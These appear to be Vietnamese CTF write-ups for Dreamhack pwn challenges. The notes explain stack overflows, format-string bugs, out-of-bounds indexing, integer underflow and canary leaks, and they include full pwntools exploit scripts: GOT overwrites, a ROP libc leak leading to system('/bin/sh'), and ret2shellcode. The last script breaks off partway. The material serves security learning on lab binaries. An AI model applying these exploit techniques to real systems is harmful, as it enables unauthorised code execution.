# msnw
Bài sẽ liên tục yêu cầu nhập và in ra những gì mình nhập, hàm chính
![image](https://hackmd.io/_uploads/rkjHh10SMe.png)
![image](https://hackmd.io/_uploads/HJe631CrGl.png)
ta có lỗi bof ở hàm Meong, cho phép ta ghi đè 2 byte cuối của `saved_rbp`.
![image](https://hackmd.io/_uploads/Skh-AyCSzg.png)
Đồng thời có hàm Neong in lại  mảng `s`, Vì `Meong()` và `Nyang()` có layout stack giống nhau, `Nyang()` sẽ in lại dữ liệu cũ từ Meong(). Ta dùng nó để leak stack.
![image](https://hackmd.io/_uploads/SkjNx-ABfe.png)
Khi ta lấp bầy biến buf bằng 0x130 byte, hàm `Nyang` được gọi sẽ in ra 0x130 byte này + thêm `saved_rbp` do không có byte null ở cuối 
Sau đó , ta tính được offset tới địa chỉ biến buf
![image](https://hackmd.io/_uploads/S1ulrbRrGg.png)
Lỗ hổng `read(0, buf, 0x132)` trên mảng `0x130 bytes` cho phép ghi đè chính xác 2 bytes thấp của SFP. 
Ý tưởng của ta sẽ là : Sau khi có được `buff_addr`, ta sẽ tạo 1 fake rbp tai `buff_addr + 0x50`, địa chỉ hàm win tai `buff_addr + 0x58`, sau đó ghi đè 2 byte cuối của saved_rbp sao cho nó bằng `fake_rbp` tại `buff_addr + 0x58`, là do lệnh `leave`, 
```python=
from pwn import *

context.binary = exe = ELF('./msnw')
p = process(exe.path)

gdb.attach(p, gdbscript = '''
b*Meong+8 
''')
payload = b'A' * 0x130
p.sendafter(b': ', payload)
p.recvuntil(b'A' * 0x130)
stack_leak = u64(p.recv(6) + b'\0\0')
log.info(b"Stack leak: " + hex(stack_leak).encode())
buf_addr = stack_leak - 0x330


# 1. Tính toán địa chỉ mảng buf và 2 bytes SFP Overwrite
fake_rbp = buf_addr + 0x50
rbp_overwrite = fake_rbp & 0xffff  # 2 byte cuối cần ghi
payload = b'A' * 0x58
log.info(b'fake rbp' + hex(fake_rbp).encode())
payload += p64(exe.sym['Win'])
payload = payload.ljust(0x130, b'C')
payload += p16(rbp_overwrite)
p.sendafter(b': ', payload)
p.interactive()
```
#  basic_exploitation_002
![image](https://hackmd.io/_uploads/BkaHF80Hzg.png)
Lỗi fmt , ta sẽ ghi đè got của exit thành hàm `get_shell`.
![image](https://hackmd.io/_uploads/rkEwT1J8zl.png)

## fmtstr_payload
Ta có thể dùng payload
`fmtstr_payload(1, {got_exit: get_shell})`
Trong đó 
`fmtstr_payload(offset, {địa_chỉ_cần_ghi: giá_trị_sẽ_ghi})`
## dùng tay
Ta có địa chỉ
```
got_exit = 0x804a024
get_shell = 0x8048609
plt_exit =  0x08048476
```
Ta thấy 2 byte cuối khác nhau nên chỉ cần thay đổi plt_exit thành get_shell
DO là kiến trúc x32, tham số đầu tiên sẽ ở trên stack thay vì thanh ghi , nên ta dùng `%1hn`, chỉ cần ghi đè 2 byte cuối `0x8609` , ta có payload:
```
payload = p32(got_exit) 
payload += f'%{0x8609-4}c%1$hn'.encode()
```
# basic_exploitation_003
Source code : 
![image](https://hackmd.io/_uploads/rkGISIkIfl.png)
![image](https://hackmd.io/_uploads/Bk51ewJUMx.png)
Hàm get_shell
![image](https://hackmd.io/_uploads/HkbFrUyIfx.png)
Bài này ta có lỗi nằm ở `sprintf(stack_buf, heap_buf);`
Chức năng chính của hàm là dùng để định dạng và ghi chuỗi dữ liệu vào một bộ đệm (mảng ký tự) thay vì in ra màn hình console như hàm printf
Ta sẽ nhập dữ liệu vào `heap_buff` , sau đó gọi `sprintf(stack_buf, heap_buf);` : 
```
- destination = stack_buf
- format      = heap_buf
```
Do sprintf không có format => fmt => lẽ ra phải là `sprintf(stack_buf, "%s", heap_buf);`
## cách 1 : ghi đè got printf
![image](https://hackmd.io/_uploads/BJli_jyIGx.png)
Tương tự trên , ta thay đổi 2 byte cuối , tuy nhiên bị crash nên sẽ ghi đè từng byte 1
![image](https://hackmd.io/_uploads/BJVBRoJIzx.png)
```python=
from pwn import *

exe = ELF('./basic_exploitation_003')
# p = process(exe.path)
p = remote('host3.dreamhack.games', 16136)
get_shell = 0x08048669
got_printf = 0x804a010
# test
got_printf1 = exe.got['printf']
get_shell1= exe.symbols['get_shell']
# test
#gdb.attach(p, gdbscript = '''
#b *main+84
#''')
payload  = p32(got_printf)
payload += p32(got_printf + 1)
payload += f'%{(0x69 - 8)}c%1$hhn'.encode()
payload += f'%{0x86 - 0x69}c%2$hhn'.encode()
p.send(payload)

p.interactive() 
```
## Cách 2 : bof + fmt
Ta có đoạn nhập dữ liệu
```cpp=
char *heap_buf = (char *)malloc(0x80);
char stack_buf[0x90] = {};
read(0, heap_buf, 0x80);
sprintf(stack_buf, heap_buf);
```
Biến đích `stack_buf` nằm trên Stack, có kích thước 0x90 (144 byte).
Đầu vào `heap_buf` chỉ cho phép nhập tối đa 0x80 (128 byte).
Vấn đề: Để thực hiện BOF ghi đè được địa chỉ trả về (Return Address), ta cần ghi một lượng dữ liệu lớn hơn kích thước của stack_buf (144 byte). Tuy nhiên, hàm read đã giới hạn lượng dữ liệu truyền vào heap_buf chỉ ở mức 128 byte. Do đó, không thể dùng phương pháp padding truyền thống (như nhập 156 chữ 'A').
Nhưng sau đó:
```
sprintf(stack_buf, heap_buf);
```
sprintf sẽ xử lý format string rồi ghi kết quả vào stack_buf
Ví dụ mình nhập:
```
%156c
```
Input chỉ dài 5 byte, nhưng sau khi sprintf xử lý, nó tạo ra khoảng 156 byte output rồi ghi vào stack_buf.
=> SUy ra
```
format string bug → tạo output dài → overflow stack_buf → ghi đè RET
```
KHi đó payload chỉ còn `payload  = b'%156c' + p32(get_shell)`
# Out of bound
![image](https://hackmd.io/_uploads/H1fILseUGg.png)
source:
```cpp=
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>
#include <string.h>

char name[16];

char *command[10] = { "cat",
    "ls",
    "id",
    "ps",
    "file ./oob" };
void alarm_handler()
{
    puts("TIME OUT");
    exit(-1);
}

void initialize()
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    signal(SIGALRM, alarm_handler);
    alarm(30);
}

int main()
{
    int idx;

    initialize();

    printf("Admin name: ");
    read(0, name, sizeof(name));
    printf("What do you want?: ");

    scanf("%d", &idx);

    system(command[idx]);

    return 0;
}

```
Ta có lỗi oob ở đây, mảng command chỉ có 10 phần tử
![image](https://hackmd.io/_uploads/HyO-X2x8fl.png)
nhưng lại cho ta nhập bất kì số nào, do đó ta có  thể nhập `idx` tùy ý để đọc dữ liệu ngoài mảng.
Ta sẽ nhập vào biến name = `'/bin/sh'`, rồi dùng `command[idx] = &name` để nó thực thi `system(' /bin/sh')`.
![image](https://hackmd.io/_uploads/rkBkd6gUfx.png)
Ta có lệnh `x/5wx` trong đó:
- x: Examine (kiểm tra bộ nhớ).
- 5: Số lượng phần tử cần xem.
- w: Word (đọc theo đơn vị 4 bytes).
- x: Hexadecimal (hiển thị dưới dạng mã hex).

Còn `x/s` : xem strings của địa chỉ
Lưu ý : Nguyên mẫu của hàm `system()` là: int `system(const char *command)`.
Hàm này nhận vào một con trỏ bộ nhớ trỏ tới chuỗi chứa câu lệnh, chứ không nhận trực tiếp chuỗi ký tự.
Đầu tiên ta tính số cần nhập để biến command chạm đến name.
![image](https://hackmd.io/_uploads/SyepPPDUMe.png)
Vì ta cần nhập địa chỉ để system resolve, ta sẽ nhập địa chỉ chính biến `name + 4` rồi để chuỗi `/bin/sh` ngay dưới biến name vì địa chỉ của `name + 4` = `/bin/sh`
## Script
```python=
from pwn import *

exe = ELF('./out_of_bound', checksec = False)

p  = process(exe.path) 

# p = remote('host3.dreamhack.games', 9792)
name = 0x804a0ac

payload = p32(0x804a0ac+4) + b"/bin/sh"
p.sendlineafter(b'name: ', payload)
p.sendlineafter(b'want?: ', b'19')


p.interactive()
```
# sint
Bài này lỗi chính là integer underflow dẫn tới BOF, sau đó lợi dụng:
```
signal(SIGSEGV, get_shell);
```
để lấy shell, lỗi này xảy ra khi chương trình cố gắng truy cập vào một vùng nhớ không hợp lệ hoặc không có quyền truy cập.
LỖ hổng của bài : 
```cpp=
scanf("%d", &size);
if (size > 256 || size < 0) { ... exit(0); }
read(0, buf, size - 1);
```
![image](https://hackmd.io/_uploads/SJwCTPPLzx.png)
Biến size là int ( có dấu)
Ta có nguyên mẫu hàm read:
`ssize_t read(int fd, void *buf, size_t count);`
Tham số thứ 3 (count) mang kiểu size_t (số nguyên không dấu - unsigned integer).
Khi `size = 0`, phép toán `size - 1` trả về -1. Do quá trình ép kiểu ngầm định (implicit type casting) từ số nguyên có dấu sang không dấu của tham số `size_t`, giá trị -1 bị biến đổi thành giá trị tối đa của kiểu dữ liệu (0xFFFFFFFF trên 32-bit hoặc 0xFFFFFFFFFFFFFFFF trên 64-bit).
Kết quả: Lệnh read(0, buf, -1) biến thành lệnh đọc lượng dữ liệu khổng lồ vào mảng buf kích thước 256 bytes, gây ra lỗi Buffer Overflow nghiêm trọng.
Như vậy ta sẽ nhập 0 , rồi nhập tầm 200 bytes A là có flag
# basic_rop
```cpp=
int __fastcall main(int argc, const char **argv, const char **envp)
{
_BYTE buf[64]; // [rsp+10h] [rbp-40h] BYREF
__int64 savedregs; // [rsp+50h] [rbp+0h] BYREF

memset(buf, 0, sizeof(buf));
initialize(&savedregs, argv, buf);
read(0, buf, 0x400u);
write(1, buf, 0x40u);
return 0;
}
```
Bài không có hàm nào lấy shell nên ta phải tự tìm cách gọi `system("/bin/sh")`, đầu tiên ta sẽ cần leak libc .
```
Stage 1: leak libc bằng write(1, read@got, 0x40)
Stage 2: tính libc base
Stage 3: gọi system("/bin/sh")
```
## Leak libc
Để leak được libc , ta sẽ dùng `write(1, read@got, 0x40)`
Trong chương trình có:
```
read(0, buf, 0x400);
write(1, buf, sizeof(buf));
```
`read()` là hàm libc. Khi chương trình chạy, địa chỉ thật của `read()` trong libc sẽ được lưu trong GOT.
Tiếp thì `buf = read@got`: địa chỉ vùng nhớ muốn in ra
Nó sẽ in nội dung tại `read@got`, tức là leak được:
```
read_leak = địa chỉ thật của read trong libc
```
Ta có quy ước tham số:
```
rdi = arg1
rsi = arg2
rdx = arg3
```
Muốn gọi:
```
write(1, read@got, 0x40);
```
ta cần:
```
rdi = 1
rsi = read@got
rdx = 0x40
rip = write@plt
```
Lưu ý : bài này không có `pop_rdx`, ta sẽ tận dụng giá trị đã tồn tại trên thanh ghi này.
![image](https://hackmd.io/_uploads/B1Y_G9YUMx.png)
Ta thấy sau khi hàm `write` kết thúc, debug thấy rdx vẫn có giá trị 0x40.
![image](https://hackmd.io/_uploads/SkEOXcK8zg.png)
Như vậy ta có payload:
```python=
payload = b"A" *72
payload += p64(pop_rdi) + p64(1)
payload += p64(pop_rsi_r15) + p64(exe.got["read"])
payload += p64(0)   # thiết lập cho r15
payload += p64(exe.plt["write"])    # gọi hàm write
payload += p64(exe.sym["main"])     # thực thi lại main
p.send(payload)

p.recvuntil("A" * 0x40)
leak_read = p.recv(8) # nhận 8 byte tiếp
leak_read = u64(leak_read[:8])
log.info("leak_read " + hex(leak_read))
```
Tại sao lại có `leak_read = u64(leak_read[:8])` ?
Vì Dữ liệu được trả về từ p.recv(8) mang kiểu dữ liệu là chuỗi byte (Ví dụ: b'\xa0\x32\xe5\xf7\xff\x7f\x00\x00'). Python không thể thực hiện các phép toán số học (như phép trừ offset read_leak - libc.sym["read"]) trực tiếp trên kiểu dữ liệu này. Hàm u64 giải quyết vấn đề đó qua các bước kỹ thuật sau:

- Chuyển đổi Little-Endian: Kiến trúc x86_64 lưu trữ dữ liệu bộ nhớ theo cơ chế Little-Endian. Điều này có nghĩa là byte ít quan trọng nhất (Least Significant Byte - LSB) được lưu ở địa chỉ thấp nhất và sẽ được lệnh write in ra đầu tiên. Hàm u64 (Unpack 64-bit) đọc chuỗi byte này và đảo ngược thứ tự các byte lại theo chuẩn Big-Endian để khôi phục giá trị toán học thực tế của địa chỉ (Ví dụ biến b'\xa0\x32\xe5\xf7\xff\x7f\x00\x00' thành giá trị hex 0x00007ffff7e532a0).
- Ép kiểu dữ liệu (Type Casting): Chuyển đổi dữ liệu từ định dạng bytes (b'...') sang kiểu số nguyên (int) chuẩn của Python.
- Tham số cắt chuỗi [:8]: leak_read[:8] là thao tác Slicing trong Python, lấy tối đa 8 phần tử đầu tiên của mảng. Hàm u64() yêu cầu cấu trúc đầu vào phải có độ dài tuyệt đối là 8 bytes, nếu vượt quá sẽ phát sinh lỗi (ValueError).

Sau khi có được `leak_read`, ta sẽ tìm được `base_libc = leak_read - 0xec980`
Có thể dùng `libc.address = read_leak - libc.sym["read"]`
## payload gọi System("/bin/sh")
```
system_addr = libc.sym["system"]
binsh_addr = next(libc.search(b"/bin/sh"))
```
Sau khi set libc, ta chỉ cần làm như trên là có được các địa chỉ cần thiết.
Payload
```python=
payload += p64(pop_rdi)
payload += p64(binsh_addr)
payload += p64(system_addr)
p.send(payload)
```
## full payload
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF("./basic_rop_x64_patched")
libc = ELF("./libc.so.6")

context.binary = exe
# p = process([exe.path])
p = remote("host3.dreamhack.games", 11514)

#gdb.attach(p, gdbscript = '''
#    b*main+67
            
#''')

# rop
pop_rdi = 0x400883
pop_rsi_r15 = 0x400881
ret = 0x00000000004005a9

# stage 1 : leak libc
payload = b"A" *72
payload += p64(pop_rdi) + p64(1)
payload += p64(pop_rsi_r15) + p64(exe.got["read"])
payload += p64(0)   # thiết lập cho r15
payload += p64(exe.plt["write"])    # gọi hàm write
payload += p64(exe.sym["main"])     # thực thi lại main
p.send(payload)


p.recvuntil("A" * 0x40)
leak_read = p.recv(8) # nhận 8 byte tiếp
leak_read = u64(leak_read[:8])
log.info("leak_read " + hex(leak_read))

# stage 2 : thực thi system("/bin/shd")
base_libc = leak_read - 0xec980
libc.address = leak_read - libc.sym["read"]
system_addr = libc.sym["system"]
binsh_addr = next(libc.search(b"/bin/sh"))

payload = b"A" * 72
payload += p64(pop_rdi)
payload += p64(binsh_addr)
payload += p64(system_addr)
p.send(payload)

p.interactive()
```
# block bof
![image](https://hackmd.io/_uploads/HJl5EGoLGe.png)
![image](https://hackmd.io/_uploads/HkTTEGoIMe.png)
![image](https://hackmd.io/_uploads/HkxJSGoIGg.png)
Ta có Hàm scanf cho nhập không giới hạn => bof
Hàm check có điều kiện độ dài ngăn không cho bof, ta sẽ cần bypass hàm này để nhảy đến hàm `get_shell`.
Để bypass thì ta sẽ lấy đầy biến `s` của ta bằng byte null, do strlen không đếm các byte này 
## script
```python=
from pwn import *

exe = ELF("./block_bof", checksec=False)

p = remote("host3.dreamhack.games", 10585)  # đổi đúng port đang active

rop = ROP(exe)
ret = rop.find_gadget(['ret'])[0]
p.sendlineafter(b'??', b'A' * 10)

payload = b"Hehe"
payload = payload.ljust(56, b"\0")
payload += p64(ret) # do server
payload += p64(exe.sym['get_sehll'])  

p.sendlineafter(b"commnet : ", payload)

p.interactive()
```
# Environ
```cpp=
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <signal.h>

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

int main()
{
    char buf[16];
    size_t size;
    long value;
    void (*jump)();

    initialize();

    printf("stdout: %p\n", stdout);

    printf("Size: ");
    scanf("%ld", &size);

    printf("Data: ");
    read(0, buf, size);

    printf("*jmp=");
    scanf("%ld", &value);

    jump = *(long *)value;
    jump();

    return 0;
}

```
Chương trình sẽ in ra địa chỉ `stdout`,buf có kích thước 16 bytes, nhưng chương trình cho phép người dùng tự định nghĩa kích thước đọc size qua lệnh `read(0, buf, size)`;, Chương trình yêu cầu nhập một số nguyên vào biến `value`. Sau đó ép kiểu `value` thành con trỏ `long*`, , giải tham chiếu  để lấy giá trị tại địa chỉ đó gán cho con trỏ hàm `jump`, và thực thi `jump()`
`jump = *(long *)value;`, Nó sẽ lấy value làm địa chỉ, rồi đọc 8 byte tại địa chỉ đó.
```
Biến value (ví dụ: 0x1000)
|
V
Tại địa chỉ 0x1000 chứa giá trị: 0x400500
|
V
RIP nhảy đến thực thi lệnh tại: 0x400500
```
```cmd=
 checksec environ_patched
[*] '/mnt/k/PWN/ctf/Dreamhack/environ/environ_patched'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x3fe000)
    Stack:      Executable
    RWX:        Has RWX segments
    RUNPATH:    b'.'
    Stripped:   No
```
Checksec thấy stack thực thi được => ret2shellcode
Bài này mình học được kỹ thuật mới dùng `__environ` để lấy địa chỉ stack, rồi cho chương trình nhảy vào `shellcode` trên stack.
ta thấy chương trình in ra địa chỉ thật của `stdout` => tính được libc base => tính được `__environ`(trỏ tới vùng environment trên stack) => tính được địa chỉ shellcode => Nhảy vào shellcode.
Vì bài cho phép ta nhập tùy ý nên có thể cho shellcode vào bài

## __environ
Trong libc có một biến tên là: `extern char **__environ;`
Là tên một biến hoặc hàm dùng để quản lý biến môi trường (environment variables)
Do đó, bản thân vùng nhớ của biến environ (nằm trong phân vùng libc) chứa một địa chỉ thuộc vùng nhớ Stack.
Hiểu đơn giản thì :
```
__environ nằm trong libc
giá trị của __environ trỏ lên stack
```
Ví dụ:
```
địa chỉ của __environ:       0x7ffff7fae320
giá trị tại __environ:       0x7fffffffe218
```
Tức là:
```
*(long *)0x7ffff7fae320 = 0x7fffffffe218
```
Nếu ta nhập:
```
value = địa_chỉ___environ
```
thì chương trình làm:
```
jump = *(long *)__environ;
```
và jump sẽ trở thành một địa chỉ trên stack, ta sẽ khiến địa chỉ này thành địa chỉ shellcode.
## Exploit
Ta có lỗi bof cho phép ghi đè số byte tùy ý, thế nên nếu ghi đủ lớn sẽ ghi đè được giá trị của `__environ` thành địa chỉ shellcode thì sẽ thực thi được nó.
![image](https://hackmd.io/_uploads/ByT43OoIzx.png)
![image](https://hackmd.io/_uploads/S1Jr3ujLzg.png)
=> offset từ biến buf đến giá trị `__environ` là `0x118`
`stdout_addr = int(p.recvline().strip(), 16)`
Làm sạch dữ liệu và ép kiểu
 - strip(): Loại bỏ các khoảng trắng và ký tự ngắt dòng (\n)
 - int(..., 16): Chuyển đổi chuỗi byte hệ thập lục phân (hex) thành số nguyên (integer)

Khi gọi `libc.sym["_IO_2_1_stdout_"]`, pwntools thực hiện tra cứu tên này trong bảng ký hiệu và trả về offset tĩnh tương ứng. Với phiên bản libc (2.23) của bài tập này, giá trị trả về chính xác là 0x3c5620.
nên ta có `libc.address = stdout_leak  - libc.sym["_IO_2_1_stdout_"]`.
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF("./environ_patched")
libc = ELF("./libc.so.6")

context.binary = exe

p = process([exe.path])
# p= remote("host3.dreamhack.games", 24178) 
gdb.attach(p)

# p = remote("addr", 1337)

p.recvuntil(b'stdout: ')
stdout_leak = int(p.recvline().strip(), 16)

libc.address = stdout_leak  - libc.sym["_IO_2_1_stdout_"]
# hoặc libc.address = stdout_leak - 0x3c5620

environ = libc.sym["__environ"]    # lấy __environ trong libc vì nó trỏ tới stack
log.info(f"stdout leak = {hex(stdout_leak)}")
log.info(f"libc base   = {hex(libc.address)}")
log.info(f"__environ   = {hex(environ)}")

shellcode = asm(shellcraft.sh())

payload = b"\0"* 0x118 + shellcode
p.sendlineafter(b"Size: ", str(len(payload)).encode()) # .encode(): Chuyển đổi chuỗi Unicode "304" thành mảng byte thô b"304" theo chuẩn mã hóa UTF-8. Điều này là bắt buộc vì luồng I/O của tiến trình (pipes) chỉ chấp nhận truyền tải dữ liệu dưới dạng luồng byte.
p.sendafter(b'Data: ', payload)
p.sendlineafter(b"*jmp=", str(environ).encode())
p.interactive()
```
Tại sao phải sử dụng tuần tự str() và .encode()?
Quá trình này là việc chuyển đổi chuỗi kiểu dữ liệu (Data Type Casting) theo trình tự: Integer -> String -> Bytes.

Lý do dùng str():

- Các biến như environ (địa chỉ bộ nhớ) hoặc len(payload) (kích thước) mang kiểu dữ liệu số nguyên (int) trong Python.

- Chương trình C đích đang giao tiếp qua luồng Standard Input (stdin) và sử dụng hàm scanf("%ld", ...). Hàm scanf phân tích cú pháp dữ liệu đầu vào dưới dạng văn bản (ASCII), sau đó tự chuyển đổi chuỗi văn bản đó thành số.

- Hàm str() thực hiện việc chuyển đổi giá trị số nguyên trong Python (ví dụ: 0x7ffff7dd2620) thành một chuỗi ký tự biểu diễn giá trị thập phân của số đó (ví dụ: "140737351853600").

Lý do dùng .encode():

- Kiểu dữ liệu chuỗi (str) trong Python 3 được mã hóa dưới dạng Unicode.

- Giao tiếp liên tiến trình (IPC) trên Linux thông qua các đường ống (pipes) hoặc socket chỉ truyền tải các luồng byte thô (raw bytes). Các hàm của pwntools được thiết kế nghiêm ngặt để chỉ nhận tham số đầu vào là đối tượng kiểu bytes.

- Hàm `.encode()` chuyển đổi chuỗi Unicode "140737351853600" thành một mảng byte ASCII chuẩn: b"140737351853600", để có thể truyền vào tiến trình C

# ssp_0
ta có source
```cpp=
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>


void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}


void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    signal(SIGALRM, alarm_handler);
    alarm(30);
}

void get_shell() {
    system("/bin/sh");
}

int main(int argc, char *argv[]) {
    long addr;
    long value;
    char buf[0x40] = {};

    initialize();


    read(0, buf, 0x80);

    printf("Addr : ");
    scanf("%ld", &addr);
    printf("Value : ");
    scanf("%ld", &value);

    *(long *)addr = value;

    return 0;
}

```
Hàm main cho ta nhập tối đa `0x80` vào biến buf chỉ có `0x40` => bof.
Ghi đè tùy ý (`Arbitrary Write`): Chương trình cho phép nhập một địa chỉ (addr) và một giá trị (value) rồi tiến hành ghi đè `*(long *)addr = value`.
Checksec 
![image](https://hackmd.io/_uploads/ryg6ZdHvfl.png)
Ta có canary => không thể bof.
Ý tưởng khai thác:
- Tận dụng lỗi tràn bộ nhơ để kích hoạt cơ chế kiểm tra bảo mật `__stack_chk_fail`.
- Thay đổi địa chỉ của hàm `__stack_chk_fail` trong bảng GOT thành địa chỉ của hàm `get_shell` có sẵn trong chương trình để chiếm quyền điều khiển.
```
read() làm hỏng canary
        ↓
nhập addr/value
        ↓
*(long *)addr = value
        ↓
addr = GOT[__stack_chk_fail]
value = get_shell
        ↓
main return
        ↓
canary check fail
        ↓
gọi __stack_chk_fail()
        ↓
nhưng GOT đã bị sửa thành get_shell()
        ↓
system("/bin/sh")
```
## Script
```python=
from pwn import *

exe = ELF('./ssp_000', checksec = False)

# p = process('./ssp_000')
p = remote("host3.dreamhack.games", 16453 )
got_stack_chk_fail = 0x601020
plt_stack_chk_fail = 0x4006d6
get_shell = 0x4008ea


p.send('A' * 0x80)
p.sendlineafter(b'Addr : ', str(0x601020).encode())
p.sendlineafter(b"Value :", str(0x4008ea).encode())

p.interactive()
```
Hoặc có thể ghi 
```python=
p.sendlineafter(b"Addr : ", str(exe.got["__stack_chk_fail"]).encode())
p.sendlineafter(b"Value : ", str(exe.sym["get_shell"]).encode())
```
## ssp_001
Source : 
```cpp=
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>
void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}
void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(30);
}
void get_shell() {
    system("/bin/sh");
}
void print_box(unsigned char *box, int idx) {
    printf("Element of index %d is : %02x\n", idx, box[idx]);
}
void menu() {
    puts("[F]ill the box");
    puts("[P]rint the box");
    puts("[E]xit");
    printf("> ");
}
int main(int argc, char *argv[]) {
    unsigned char box[0x40] = {};
    char name[0x40] = {};
    char select[2] = {};
    int idx = 0, name_len = 0;
    initialize();
    while(1) {
        menu();
        read(0, select, 2);
        switch( select[0] ) {
            case 'F':
                printf("box input : ");
                read(0, box, sizeof(box));
                break;
            case 'P':
                printf("Element index : ");
                scanf("%d", &idx);
                print_box(box, idx);
                break;
            case 'E':
                printf("Name Size : ");
                scanf("%d", &name_len);
                printf("Name : ");
                read(0, name, name_len);
                return 0;
            default:
                break;
        }
    }
}
```
Chương trình này là 1 trình quản lí dữ liệu, sẽ cho ta nhập các box , in dữ liệu ra.
Ở đây ta có lỗi oob, chương trình không kiểm tra số ta nhập có hợp lệ không ,
Và lỗi bof ở case `E` : file cho ta nhập size tùy ý trong khi biến name có `0x40` byte => nhập nhiều hơn `0x40`.
![image](https://hackmd.io/_uploads/SkZAHe8PGx.png)
Xem 1 chút cách các biến sắp xếp.
ta thấy canary ở vị trí `ebp - 0x08`
![image](https://hackmd.io/_uploads/r14WIlUPfx.png)
Vị trí biến box là ở `ebp- 0x88` => ta sẽ nhập box tùy ý => Rồi nhập từ `0x80` -> `0x80+ 4` ở chức năng `P` (do chương trình in ra từng byte 1 => phải nhập từng cái để leak ra).
Sau khi có được canary , ta sẽ dễ dàng bof để nó return vào hàm `get_shell`
## Script
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF('ssp_001', checksec=False)
# libc = ELF('', checksec=False)
context.binary = exe


# p = process([exe.path])
p = remote(b"host3.dreamhack.games", 17201)

get_shell = exe.symbols['get_shell']
canary = b""
for i in range(4):
    p.sendlineafter(b"> ", b"P")
    p.sendlineafter(b"Element index : ", str(128+i).encode())
    p.recvuntil(b"is : ")
    leak_bytes =  int(p.recvline().strip(), 16)
    canary += p8(leak_bytes)

canary = u32(canary)

log.info(f"canary = {hex(canary)}")

payload = b"A" * 0x40
payload += p32(canary)
payload += b"A" * 8
payload += p32(get_shell)
p.sendlineafter(b"> ", b"E")
p.sendlineafter(b"Name Size : ", str(len(payload)).encode())
p.sendafter(b"Name : ", payload)


p.interactive()

```
# Take Note pwntools
Các kiểu dữ liệu trong python:
```
int     : số trong Python, ví dụ 1234, 0xdeadbeef
str     : chuỗi Python, ví dụ "1234"
bytes   : dữ liệu raw gửi qua socket/process, ví dụ b"1234"
```
## 1. Gửi dữ liệu (Sending Data)
Mục tiêu của việc gửi dữ liệu là chuyển đổi các kiểu dữ liệu trong Python (chuỗi, số nguyên) thành luồng byte thô trước khi đưa vào đường ống (pipe).
### Kịch bản 1: Gửi chuỗi ký tự ASCII cố định
Thực thi: Sử dụng tiền tố b trước chuỗi.

Ví dụ: p.sendline(b"cat flag.txt")

Bản chất: Trình thông dịch khởi tạo trực tiếp chuỗi dưới định dạng mảng byte thay vì Unicode. Lệnh sendline sẽ tự động thêm 0x0a (\n) vào cuối
### Kịch bản 2: Gửi số nguyên dưới dạng văn bản (ASCII)
Thực thi: Chuyển số thành str, sau đó dùng phương thức `.encode()`.

Ví dụ: Chương trình yêu cầu nhập số lượng byte: `size = 128`.
```python=
size = 128
p.sendlineafter(b"Size: ", str(size).encode())
```
Bản chất: `str(128)` tạo ra chuỗi Unicode "128". Hàm `.encode()` mã hóa nó thành mảng byte b"128" (tương ứng mã `hex: 0x31 0x32 0x38`) để Pwntools có thể gửi đi.
### Kịch bản 3: Gửi địa chỉ hoặc dữ liệu thô (Raw Binary) để ghi đè bộ nhớ
Thực thi: Sử dụng hàm đóng gói p32() (cho 32-bit) hoặc p64() (cho 64-bit).

Ví dụ: Ghi đè Return Address.
```python=
target_addr = 0x08048420
payload = b"A" * 64 + p32(target_addr)
p.send(payload)
```
Bản chất: `p32(0x08048420)` tự động dịch số nguyên thành chuỗi 4 byte theo cấu trúc Little-Endian: `b"\x20\x84\x04\x08"`. Kỹ thuật này bắt buộc phải dùng khi ghi đè trực tiếp lên RAM/Stack.
# one-shot

![image](https://hackmd.io/_uploads/SkIxASiwfg.png)
Ta có source:
```cpp=
// gcc -o oneshot1 oneshot1.c -fno-stack-protector -fPIC -pie

#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

int main(int argc, char *argv[]) {
    char msg[16];
    size_t check = 0;

    initialize();

    printf("stdout: %p\n", stdout);

    printf("MSG: ");
    read(0, msg, 46);

    if(check > 0) {
        exit(0);
    }

    printf("MSG: %s\n", msg);
    memset(msg, 0, sizeof(msg));
    return 0;
}
```
Trong ida:
![image](https://hackmd.io/_uploads/HkPfbIiwGl.png)
Ta có lỗi bof ở đây, cho phép ghi đè biến check , rbp , rip, do có biến check yêu cầu khác 0 nên ta phải chú ý payload.
Ta có thể tính offset từ biến buf tới v5 là 24 do 2 biến này nối tiếp nhau ( hoặc nhìn stack `20h - 8h = 18h = 24`)
Chương trình không có hàm `get_shell` nên ta phải tự gọi .
Chương trình có in ra địa chỉ của `stdout` => leak libc => gọi one_gadget
![image](https://hackmd.io/_uploads/r1x938oPfg.png)
Ta thấy ở đoạn cuối chương trình
![image](https://hackmd.io/_uploads/S1m2NDoDfg.png)
có lệnh `mov eax, 0x0` => chọn được cái `one_gadget` là `0x45216`.
## payload
```python=
#!/usr/bin/env python3

from pwn import *

exe = ELF("./oneshot_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.23.so")

context.binary = exe

p = process('./oneshot_patched')


gdb.attach(p , gdbscript = '''
b*main+109
''')
p.recvuntil("stdout: ")
stdout_leak = int(p.recvline().strip(), 16)
